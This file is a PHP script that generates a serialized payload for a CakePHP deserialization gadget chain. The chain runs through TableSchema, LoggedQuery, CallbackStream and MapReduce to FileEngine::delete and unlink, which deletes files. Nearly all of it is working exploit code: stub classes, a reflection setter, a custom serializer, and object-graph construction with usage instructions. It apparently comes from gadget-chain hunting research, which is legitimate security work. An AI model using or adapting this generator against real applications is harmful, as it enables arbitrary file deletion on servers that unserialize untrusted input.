<?php
/**
 * PHP deserialization-chain payload generator
 * project: cakephp  chain: fd-x4
 * chain: TableSchema::__unserialize → sprintf cast -> LoggedQuery cast -> CallbackStream -> MapReduce -> [FileEngine,'delete'] → @unlink — FileEngine.php:270
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-x4.php > payload.ser
 */

namespace Cake\Database\Schema {
#[\AllowDynamicProperties]
class TableSchema {
    public $_table;
    public $_columns;
    public $_typeMap;
    public $_indexes;
    public $_constraints;
    public $_options;
    public $_temporary;
}
}

namespace Cake\Database\Log {
#[\AllowDynamicProperties]
class LoggedQuery {
    public $driver;
    public $query;
    public $took;
    public $params;
    public $numRows;
    public $error;
}
}

namespace Cake\Http {
#[\AllowDynamicProperties]
class CallbackStream {
    public $callback;
}
}

namespace Cake\Collection\Iterator {
#[\AllowDynamicProperties]
class MapReduce {
    public $_intermediate;
    public $_result;
    public $_executed;
    public $_data;
    public $_mapper;
    public $_reducer;
    public $_counter;
}
}

namespace Cake\Cache\Engine {
#[\AllowDynamicProperties]
class FileEngine {
    public $_defaultConfig;
    public $_groupPrefix;
    public $_eventClass;
    public $_config;
    public $_configInitialized;
    public $_init;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Cake\\Database\\Schema\\TableSchema'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00_table", "\x00*\x00_columns", "\x00*\x00_typeMap", "\x00*\x00_indexes", "\x00*\x00_constraints", "\x00*\x00_options", "\x00*\x00_temporary"];
setp($v1, "_table", "hunt");
setp($v1, "_columns", []);
setp($v1, "_typeMap", []);
$v7 = (new \ReflectionClass('Cake\\Database\\Log\\LoggedQuery'))->newInstanceWithoutConstructor();
$v7->__props = ["\x00*\x00driver", "\x00*\x00query", "\x00*\x00took", "\x00*\x00params", "\x00*\x00numRows", "\x00*\x00error"];
setp($v7, "driver", null);
setp($v7, "query", "?");
setp($v7, "took", 0.0);
$v12 = (new \ReflectionClass('Cake\\Http\\CallbackStream'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00*\x00callback"];
$v14 = (new \ReflectionClass('Cake\\Collection\\Iterator\\MapReduce'))->newInstanceWithoutConstructor();
$v14->__props = ["\x00*\x00_intermediate", "\x00*\x00_result", "\x00*\x00_executed", "\x00*\x00_data", "\x00*\x00_mapper", "\x00*\x00_reducer", "\x00*\x00_counter"];
setp($v14, "_intermediate", []);
setp($v14, "_result", []);
setp($v14, "_executed", false);
setp($v14, "_data", ["k" => "fd-x4-target.txt"]);
$v21 = (new \ReflectionClass('Cake\\Cache\\Engine\\FileEngine'))->newInstanceWithoutConstructor();
$v21->__props = ["\x00*\x00_defaultConfig", "\x00*\x00_groupPrefix", "\x00*\x00_eventClass", "\x00*\x00_config", "\x00*\x00_configInitialized", "\x00*\x00_init"];
setp($v21, "_defaultConfig", ["duration" => 3600, "groups" => [], "lock" => true, "mask" => 436, "dirMask" => 511, "path" => null, "prefix" => "cake_", "serialize" => true]);
setp($v21, "_groupPrefix", "");
setp($v21, "_eventClass", "Cake\\Event\\Event");
setp($v21, "_config", ["path" => "/data/phpggc-hunt/projects/cakephp/expand/proof/fd-x4-dir/", "prefix" => "", "duration" => 3600, "groups" => [], "lock" => true, "mask" => 436, "dirMask" => 511, "serialize" => true]);
setp($v21, "_configInitialized", false);
setp($v21, "_init", true);
setp($v14, "_mapper", [0 => $v21, 1 => "delete"]);
setp($v14, "_reducer", null);
setp($v14, "_counter", 0);
setp($v12, "callback", [0 => $v14, 1 => "getIterator"]);
setp($v7, "params", [0 => $v12]);
setp($v7, "numRows", 0);
setp($v7, "error", null);
setp($v1, "_indexes", ["hunt_idx" => ["type" => $v7]]);
setp($v1, "_constraints", []);
setp($v1, "_options", []);
setp($v1, "_temporary", false);

echo hunt_ws($v1);
}
